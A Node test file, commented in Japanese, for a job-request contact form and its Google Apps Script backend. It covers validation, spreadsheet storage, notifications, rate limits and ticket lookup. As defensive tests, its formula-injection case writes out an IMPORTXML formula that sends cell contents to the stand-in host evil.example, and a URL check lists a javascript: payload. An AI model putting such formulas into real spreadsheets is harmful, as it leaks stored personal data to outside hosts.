/*
 * お仕事依頼フォームのテスト
 *   - 入力チェック（サイト側 validate.js と、送信先 gas/Code.gs の規則が一致していること）
 *   - 受付の流れ（保存・通知・ボット対策・件数の上限・二重送信・数式インジェクション対策）
 *   - 受付番号による対応状況の確認
 *
 * 実行: node --test（リポジトリの直下で）
 */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import {
  validateRequest, CATEGORIES, LIMITS, TICKET_PATTERN, suggestEmail, normalizeTicket, messageFor, MESSAGES
} from '../assets/js/lib/validate.js';
import { createGas, validPayload } from './helpers/gas-mock.mjs';

const long = (char, count) => char.repeat(count);

/* ============================== 入力チェック ============================== */
describe('入力チェック', () => {
  test('正しい入力は通り、前後の空白などが整えられる', () => {
    const result = validateRequest(validPayload({ name: '  山田　 太郎 ', email: ' Taro@Example.com ', message: '\r\n依頼の内容です。よろしくお願いします。\r\n' }));
    assert.equal(result.ok, true);
    assert.deepEqual(result.errors, {});
    assert.equal(result.value.name, '山田 太郎');
    assert.equal(result.value.email, 'Taro@Example.com');
    assert.equal(result.value.message, '依頼の内容です。よろしくお願いします。');
  });

  test('本名とメールアドレスは必須', () => {
    const result = validateRequest(validPayload({ name: '   ', email: '' }));
    assert.equal(result.ok, false);
    assert.equal(result.errors.name, 'required');
    assert.equal(result.errors.email, 'required');
  });

  test('ハンドルネームらしい名前は受け付けない', () => {
    for (const name of ['shoji1021', '@taro', 'it_gakusei', 'taro#1234', 'https://example.com', '太郎２世', '😀😀', '★太郎★']) {
      assert.equal(validateRequest(validPayload({ name })).errors.name, 'invalid', name);
    }
  });

  test('1 文字や記号だけの名前はフルネームを求める', () => {
    for (const name of ['太', 'A', '・・・', '- -', "'"]) {
      assert.equal(validateRequest(validPayload({ name })).errors.name, 'too_short', name);
    }
  });

  test('さまざまな表記の本名は通る', () => {
    for (const name of ['山田 太郎', '山田太郎', 'やまだ たろう', 'ヤマダ・タロウ', "Conan O'Brien", 'Jean-Luc Picard', 'Müller Jörg', '𠮷田 太郎', '李 小龍', 'Smith Jr.']) {
      assert.equal(validateRequest(validPayload({ name })).errors.name, undefined, name);
    }
  });

  test('名前の長さの上限', () => {
    assert.equal(validateRequest(validPayload({ name: long('あ', LIMITS.nameMax) })).errors.name, undefined);
    assert.equal(validateRequest(validPayload({ name: long('あ', LIMITS.nameMax + 1) })).errors.name, 'too_long');
  });

  test('メールアドレスの形', () => {
    for (const email of ['taro', 'taro@', '@example.com', 'taro@example', 'taro@@example.com', 'taro@exa mple', 'taro@-example.com', 'taro@example..com', '太郎@example.com']) {
      assert.equal(validateRequest(validPayload({ email })).errors.email, 'invalid', email);
    }
    for (const email of ['taro@example.com', 'taro.yamada+work@mail.example.co.jp', 'a@b.co', 'TARO@EXAMPLE.COM']) {
      assert.equal(validateRequest(validPayload({ email })).errors.email, undefined, email);
    }
  });

  test('全角で入力されたメールアドレスは半角に直してから検査する', () => {
    const result = validateRequest(validPayload({ email: 'ｔａｒｏ＠ｅｘａｍｐｌｅ．ｃｏｍ' }));
    assert.equal(result.errors.email, undefined);
    assert.equal(result.value.email, 'taro@example.com');
  });

  test('メールアドレスの長さの上限', () => {
    const local = long('a', 64);
    const label = long('b', 60);
    const fits = `${local}@${label}.${label}.${label}.com`; // 251 文字
    const tooLong = `${local}@${label}.${label}.${label}.${label}.com`; // 312 文字
    assert.equal(fits.length <= LIMITS.emailMax, true);
    assert.equal(validateRequest(validPayload({ email: fits })).errors.email, undefined);
    assert.equal(validateRequest(validPayload({ email: tooLong })).errors.email, 'too_long');
  });

  test('任意の項目は空でよく、入れるなら形と長さを守る', () => {
    assert.equal(validateRequest(validPayload({ organization: '', url: '', budget: '' })).ok, true);
    for (const url of ['example.com', 'javascript:alert(1)', 'ftp://example.com/file', 'https://', 'http://a b.com']) {
      assert.equal(validateRequest(validPayload({ url })).errors.url, 'invalid', url);
    }
    assert.equal(validateRequest(validPayload({ url: `https://example.com/${long('a', 300)}` })).errors.url, 'too_long');
    assert.equal(validateRequest(validPayload({ organization: long('社', LIMITS.organizationMax + 1) })).errors.organization, 'too_long');
    assert.equal(validateRequest(validPayload({ budget: long('円', LIMITS.budgetMax + 1) })).errors.budget, 'too_long');
  });

  test('依頼内容は 10〜4000 文字', () => {
    assert.equal(validateRequest(validPayload({ message: '' })).errors.message, 'required');
    assert.equal(validateRequest(validPayload({ message: '短い' })).errors.message, 'too_short');
    assert.equal(validateRequest(validPayload({ message: long('あ', LIMITS.messageMin) })).errors.message, undefined);
    assert.equal(validateRequest(validPayload({ message: long('あ', LIMITS.messageMax) })).errors.message, undefined);
    assert.equal(validateRequest(validPayload({ message: long('あ', LIMITS.messageMax + 1) })).errors.message, 'too_long');
  });

  test('種類は決められた 3 つだけ、同意は true のときだけ', () => {
    assert.equal(validateRequest(validPayload({ category: '' })).errors.category, 'required');
    assert.equal(validateRequest(validPayload({ category: 'security' })).errors.category, 'invalid');
    assert.equal(validateRequest(validPayload({ category: 'constructor' })).errors.category, 'invalid');
    for (const consent of [false, 'true', 1, undefined, null]) {
      assert.equal(validateRequest(validPayload({ consent })).errors.consent, 'required', String(consent));
    }
  });

  test('想定外の入力（null や数値）でも落ちない', () => {
    for (const input of [null, undefined, 42, 'text', [], {}]) {
      const result = validateRequest(input);
      assert.equal(result.ok, false);
      assert.equal(result.errors.name, 'required');
    }
  });

  test('すべてのエラーコードに、画面に出す文言がある', () => {
    for (const [field, codes] of Object.entries(MESSAGES)) {
      for (const code of Object.keys(codes)) assert.ok(messageFor(field, code).length > 5, `${field}.${code}`);
    }
    assert.ok(messageFor('unknown', 'whatever').length > 0);
  });
});

/* ============================== サイト側と送信先で規則が同じか ============================== */
describe('サイト側 (validate.js) と送信先 (Code.gs) の一致', () => {
  const gas = createGas();

  test('定数が同じ', () => {
    assert.deepEqual(gas.plain(gas.context.CONFIG.CATEGORIES), CATEGORIES);
    for (const [key, value] of Object.entries(LIMITS)) assert.equal(gas.context.CONFIG.LIMITS[key], value, key);
    assert.equal(gas.context.TICKET_PATTERN.source, TICKET_PATTERN.source);
  });

  test('同じ入力に対して、同じ結果を返す', () => {
    const cases = [
      validPayload(),
      validPayload({ name: '', email: '', message: '', consent: false, category: '' }),
      validPayload({ name: 'shoji1021' }), validPayload({ name: '太' }), validPayload({ name: "Conan O'Brien" }),
      validPayload({ name: '𠮷田 太郎' }), validPayload({ name: '😀😀' }), validPayload({ name: long('あ', 61) }),
      validPayload({ name: '山田\n太郎\t ' }), validPayload({ name: '・・・' }),
      validPayload({ email: 'ｔａｒｏ＠ｅｘａｍｐｌｅ．ｃｏｍ' }), validPayload({ email: 'taro@example' }),
      validPayload({ email: 'taro @example.com' }), validPayload({ email: `${long('a', 65)}@example.com` }),
      validPayload({ url: 'example.com' }), validPayload({ url: 'https://example.com/a?b=c#d' }), validPayload({ url: `https://e.com/${long('a', 300)}` }),
      validPayload({ organization: long('社', 101) }), validPayload({ budget: long('円', 201) }),
      validPayload({ message: '短い' }), validPayload({ message: long('あ', 4001) }), validPayload({ message: 'a\r\nb\rc\u0000d\u0007e 以上です。' }),
      validPayload({ category: 'tool' }), validPayload({ category: 'other' }), validPayload({ category: 'hasOwnProperty' }),
      validPayload({ consent: 'true' }),
      { name: 42, email: ['a@b.co'], message: { text: 'x' } },
      {}
    ];
    for (const input of cases) {
      const site = validateRequest(input);
      const server = gas.plain(gas.context.validateRequest_(input));
      assert.deepEqual(server, JSON.parse(JSON.stringify(site)), JSON.stringify(input).slice(0, 80));
    }
  });
});

/* ============================== 受付 ============================== */
describe('依頼の受付 (doPost)', () => {
  test('正しい依頼は 1 行追記され、受付番号が返る', () => {
    const gas = createGas();
    const response = gas.post(validPayload());

    assert.equal(response.ok, true);
    assert.match(response.ticket, TICKET_PATTERN);
    assert.equal(response.mimeType, 'application/json');

    const sheet = gas.sheet();
    assert.ok(sheet, 'シートが自動で作られる');
    assert.deepEqual(sheet.cells[0], gas.plain(gas.context.COLUMNS));
    assert.equal(sheet.getLastRow(), 2);
    const row = sheet.cells[1];
    assert.equal(row[0], response.ticket);
    assert.ok(row[1] instanceof Date);
    assert.equal(row[2], '未対応');
    assert.equal(row[3], '山田 太郎');
    assert.equal(row[4], 'taro@example.com');
    assert.equal(row[5], '株式会社サンプル');
    assert.equal(row[6], 'Web制作・Web開発');
    assert.equal(row[7], 'コーポレートサイトの制作をお願いしたいです。');
    assert.equal(row[8], 'https://example.com/');
    assert.equal(row[9], '5万円くらい／来月末まで');
    assert.equal(row[10], '');
  });

  test('届いたら自分宛てにメールで知らせ、返信先は依頼者になる', () => {
    const gas = createGas({ ownerEmail: 'me@example.org' });
    const { ticket } = gas.post(validPayload());
    assert.equal(gas.state.mails.length, 1);
    const mail = gas.state.mails[0];
    assert.equal(mail.to, 'me@example.org');
    assert.equal(mail.replyTo, 'taro@example.com');
    assert.ok(mail.subject.includes(ticket));
    assert.ok(mail.body.includes('山田 太郎'));
    assert.ok(mail.body.includes('コーポレートサイトの制作をお願いしたいです。'));
    assert.ok(mail.body.includes('2026-11-30 12:00'), '受付日時は日本時間で書かれる');
  });

  test('通知は設定で止めたり、宛先を変えたりできる', () => {
    const off = createGas();
    off.state.props.NOTIFY = 'off';
    assert.equal(off.post(validPayload()).ok, true);
    assert.equal(off.state.mails.length, 0);

    const other = createGas();
    other.state.props.NOTIFY_EMAIL = 'inbox@example.net';
    other.post(validPayload());
    assert.equal(other.state.mails[0].to, 'inbox@example.net');
  });

  test('通知メールの送信に失敗しても、依頼は保存され成功を返す', () => {
    const gas = createGas();
    gas.state.mailFails = true;
    const response = gas.post(validPayload());
    assert.equal(response.ok, true);
    assert.equal(gas.sheet().getLastRow(), 2);
    assert.equal(gas.state.errors.length, 1);
  });

  test('本名かメールアドレスが欠けた依頼は保存しない', () => {
    const gas = createGas();
    const response = gas.post(validPayload({ name: '', email: 'not-an-email' }));
    assert.equal(response.ok, false);
    assert.equal(response.error, 'validation');
    assert.deepEqual(response.fields, { name: 'required', email: 'invalid' });
    assert.equal(gas.sheet(), null, 'シートに何も書かれない');
    assert.equal(gas.state.mails.length, 0);
  });

  test('機械的な送信をはじく（見えない入力欄・早すぎる送信）', () => {
    const gas = createGas();
    assert.deepEqual(gas.post(validPayload({ hp: 'http://spam.example' })).error, 'rejected');
    assert.deepEqual(gas.post(validPayload({ elapsedMs: 500 })).error, 'too_fast');
    assert.deepEqual(gas.post(validPayload({ elapsedMs: undefined })).error, 'too_fast');
    assert.deepEqual(gas.post(validPayload({ elapsedMs: 'abc' })).error, 'too_fast');
    assert.equal(gas.sheet(), null);
  });

  test('壊れたリクエストは bad_request', () => {
    const gas = createGas();
    assert.equal(gas.post('').error, 'bad_request');
    assert.equal(gas.post('{not json').error, 'bad_request');
    assert.equal(gas.post('[1,2,3]').error, 'bad_request');
    assert.equal(gas.post('"text"').error, 'bad_request');
    assert.equal(gas.post('null').error, 'bad_request');
    assert.equal(gas.post(JSON.stringify(validPayload({ message: long('あ', 30000) }))).error, 'bad_request');
    assert.equal(gas.plain(gas.context.doPost(undefined).getContent()).includes('bad_request'), true);
  });

  test('数式として実行されそうな入力は、ただの文字として保存する', () => {
    const gas = createGas();
    const dangerous = {
      organization: '=HYPERLINK("https://evil.example","click")',
      budget: '+81-90-0000-0000',
      message: '=IMPORTXML(CONCAT("https://evil.example/?d=",A2),"//a") を実行させる試み'
    };
    assert.equal(gas.post(validPayload(dangerous)).ok, true);
    assert.equal(gas.post(validPayload({ email: 'second@example.com', message: '-2+3 と @SUM(1+1) から始まる行です', organization: '@cmd', budget: '-1' })).ok, true);

    const sheet = gas.sheet();
    for (const row of sheet.cells) {
      for (const cell of row) {
        assert.ok(!(cell && typeof cell === 'object' && 'formula' in cell), `数式として保存されている: ${JSON.stringify(cell)}`);
      }
    }
    assert.equal(sheet.cells[1][5], dangerous.organization, '内容そのものは変えずに保存する');
    assert.equal(sheet.cells[1][7], dangerous.message);
    assert.equal(sheet.cells[1][9], dangerous.budget);
  });

  test('safeCell_ は文字列だけを対象にする', () => {
    const { context } = createGas();
    for (const text of ['=1+1', '+1', '-1', '@x', '\tx', '\rx']) assert.equal(context.safeCell_(text), `'${text}`);
    for (const text of ['普通の文字', 'a=b', '1+1', '']) assert.equal(context.safeCell_(text), text);
    const date = new Date();
    assert.equal(context.safeCell_(date), date);
    assert.equal(context.safeCell_(42), 42);
  });

  test('同じ内容の再送は行を増やさず、最初の受付番号を返す', () => {
    const gas = createGas();
    const first = gas.post(validPayload());
    const second = gas.post(validPayload());
    assert.equal(second.ok, true);
    assert.equal(second.ticket, first.ticket);
    assert.equal(second.duplicate, true);
    assert.equal(gas.sheet().getLastRow(), 2);
    assert.equal(gas.state.mails.length, 1);

    gas.advance(11 * 60 * 1000); // 10 分を過ぎたら、新しい依頼として扱う
    const third = gas.post(validPayload());
    assert.notEqual(third.ticket, first.ticket);
    assert.equal(gas.sheet().getLastRow(), 3);
  });

  test('1 分あたりの受付件数に上限がある', () => {
    const gas = createGas();
    const limit = gas.context.CONFIG.RATE.perMinute;
    for (let i = 0; i < limit; i++) {
      assert.equal(gas.post(validPayload({ email: `user${i}@example.com` })).ok, true, `${i + 1} 件目`);
    }
    const blocked = gas.post(validPayload({ email: 'one-too-many@example.com' }));
    assert.equal(blocked.error, 'rate_limited');
    assert.equal(gas.sheet().getLastRow(), 1 + limit);

    gas.advance(61 * 1000);
    assert.equal(gas.post(validPayload({ email: 'later@example.com' })).ok, true);
  });

  test('1 時間あたりの受付件数にも上限がある', () => {
    const gas = createGas();
    const { perMinute, perHour } = gas.context.CONFIG.RATE;
    let accepted = 0;
    for (let minute = 0; accepted < perHour; minute++) {
      for (let i = 0; i < perMinute && accepted < perHour; i++) {
        assert.equal(gas.post(validPayload({ email: `u${minute}-${i}@example.com` })).ok, true);
        accepted++;
      }
      gas.advance(61 * 1000);
    }
    assert.equal(gas.post(validPayload({ email: 'over-hour@example.com' })).error, 'rate_limited');
  });

  test('処理が混み合ってロックを取れないときは busy を返す', () => {
    const gas = createGas();
    gas.state.lockBusy = true;
    assert.equal(gas.post(validPayload()).error, 'busy');
    assert.equal(gas.sheet(), null);
  });

  test('受付番号は毎回違い、決まった形をしている', () => {
    const { context } = createGas();
    const tickets = new Set();
    for (let i = 0; i < 300; i++) {
      const ticket = context.newTicket_();
      assert.match(ticket, TICKET_PATTERN);
      tickets.add(ticket);
    }
    assert.equal(tickets.size, 300);
  });
});

/* ============================== 対応状況の確認 ============================== */
describe('対応状況の確認 (doGet)', () => {
  test('受付番号で、状況と日時だけが返る', () => {
    const gas = createGas();
    const { ticket } = gas.post(validPayload());
    const response = gas.get({ action: 'status', ticket });
    assert.deepEqual(Object.keys(response).sort(), ['ok', 'receivedAt', 'status', 'ticket', 'updatedAt']);
    assert.equal(response.ok, true);
    assert.equal(response.status, 'new');
    assert.equal(response.receivedAt, new Date(gas.now()).toISOString());
    assert.ok(!JSON.stringify(response).includes('山田'), '名前は返さない');
    assert.ok(!JSON.stringify(response).includes('taro@example.com'), 'メールアドレスは返さない');
  });

  test('シートの「対応状況」を書き換えると、返る状況も変わる', () => {
    const gas = createGas();
    const { ticket } = gas.post(validPayload());
    const cell = gas.sheet().getRange(2, gas.context.COL.STATUS);
    const expected = { '確認済み': 'read', '対応中': 'in_progress', '完了': 'done', '見送り': 'declined', '未対応': 'new', '想定外の値': 'new', '': 'new' };
    for (const [text, code] of Object.entries(expected)) {
      cell.setValue(text);
      assert.equal(gas.get({ action: 'status', ticket }).status, code, text);
    }
  });

  test('小文字や空白まじりの受付番号でも照会できる', () => {
    const gas = createGas();
    const { ticket } = gas.post(validPayload());
    assert.equal(gas.get({ action: 'status', ticket: ` ${ticket.toLowerCase()} ` }).ok, true);
  });

  test('形の違う番号・存在しない番号', () => {
    const gas = createGas();
    assert.equal(gas.get({ action: 'status', ticket: 'REQ-0000-0000-0000' }).error, 'bad_ticket'); // 0 は使わない文字
    assert.equal(gas.get({ action: 'status', ticket: '=1+1' }).error, 'bad_ticket');
    assert.equal(gas.get({ action: 'status' }).error, 'bad_ticket');
    assert.equal(gas.get({ action: 'status', ticket: 'REQ-ABCD-EFGH-JKMN' }).error, 'not_found'); // シートがまだない
    gas.post(validPayload());
    assert.equal(gas.get({ action: 'status', ticket: 'REQ-ABCD-EFGH-JKMN' }).error, 'not_found');
  });

  test('照会の回数にも上限がある', () => {
    const gas = createGas();
    const { ticket } = gas.post(validPayload());
    const limit = gas.context.CONFIG.RATE.statusPerMinute;
    for (let i = 0; i < limit; i++) assert.equal(gas.get({ action: 'status', ticket }).ok, true);
    assert.equal(gas.get({ action: 'status', ticket }).error, 'rate_limited');
    gas.advance(61 * 1000);
    assert.equal(gas.get({ action: 'status', ticket }).ok, true);
  });

  test('action なしは、動作確認用の応答を返す', () => {
    assert.deepEqual(createGas().get({}), { ok: true, service: 'shoji-contact', version: 1 });
  });
});

/* ============================== シートまわり ============================== */
describe('スプレッドシートの準備と編集', () => {
  test('setup は見出しつきのシートを作り、タイムゾーンを日本にする', () => {
    const gas = createGas();
    const message = gas.context.setup();
    assert.ok(message.includes('準備ができました'));
    assert.equal(gas.state.timeZone, 'Asia/Tokyo');
    const sheet = gas.sheet();
    assert.deepEqual(sheet.cells[0], gas.plain(gas.context.COLUMNS));
    assert.equal(sheet.frozenRows, 1);
    assert.equal(sheet.rules.length, 3);
    // もう一度実行しても壊れない
    gas.context.setup();
    assert.equal(sheet.getLastRow(), 1);
  });

  test('「対応状況」を書き換えると「状況の更新日時」が入る', () => {
    const gas = createGas();
    gas.post(validPayload());
    const sheet = gas.sheet();
    const { COL } = gas.context;
    const before = sheet.getCell(2, COL.UPDATED).getTime();

    gas.advance(60 * 60 * 1000);
    gas.context.onEdit({ range: sheet.getRange(2, COL.MEMO) }); // メモ欄の編集では変わらない
    assert.equal(sheet.getCell(2, COL.UPDATED).getTime(), before);

    gas.context.onEdit({ range: sheet.getRange(2, COL.STATUS) });
    assert.equal(sheet.getCell(2, COL.UPDATED).getTime(), before + 60 * 60 * 1000);

    gas.context.onEdit({ range: sheet.getRange(1, COL.STATUS) }); // 見出し行だけの編集は無視
    assert.equal(sheet.getCell(1, COL.UPDATED), '状況の更新日時');
    gas.context.onEdit(undefined); // 引数なしでも落ちない
  });

  test('通知メールのテスト送信', () => {
    const gas = createGas();
    gas.state.props.NOTIFY = 'off'; // 通知を止めていても、テスト送信は届く
    gas.context.sendTestNotification();
    assert.equal(gas.state.mails.length, 1);
    assert.ok(gas.state.mails[0].subject.includes('REQ-TEST-TEST-TEST'));
  });
});

/* ============================== サイト側だけの補助 ============================== */
describe('入力の補助', () => {
  test('メールアドレスのドメインの打ち間違いを提案する', () => {
    assert.equal(suggestEmail('taro@gmial.com'), 'taro@gmail.com');
    assert.equal(suggestEmail('taro@yahoo.cojp'), 'taro@yahoo.co.jp');
    assert.equal(suggestEmail('ｔａｒｏ＠ｇｍａｉｌ．ｃｏｎ'), 'taro@gmail.com');
    assert.equal(suggestEmail('taro@gmail.com'), null);
    assert.equal(suggestEmail('taro'), null);
    assert.equal(suggestEmail(''), null);
  });

  test('受付番号の入力ゆれを直す', () => {
    assert.equal(normalizeTicket('REQ-ABCD-EFGH-JKMN'), 'REQ-ABCD-EFGH-JKMN');
    assert.equal(normalizeTicket(' req-abcd-efgh-jkmn '), 'REQ-ABCD-EFGH-JKMN');
    assert.equal(normalizeTicket('abcdefghjkmn'), 'REQ-ABCD-EFGH-JKMN');
    assert.equal(normalizeTicket('REQ ABCD EFGH JKMN'), 'REQ-ABCD-EFGH-JKMN');
    assert.equal(normalizeTicket('REQ-ABCD-EFGH'), null);
    assert.equal(normalizeTicket('REQ-0000-0000-0000'), null);
    assert.equal(normalizeTicket(''), null);
    assert.equal(normalizeTicket(null), null);
  });
});
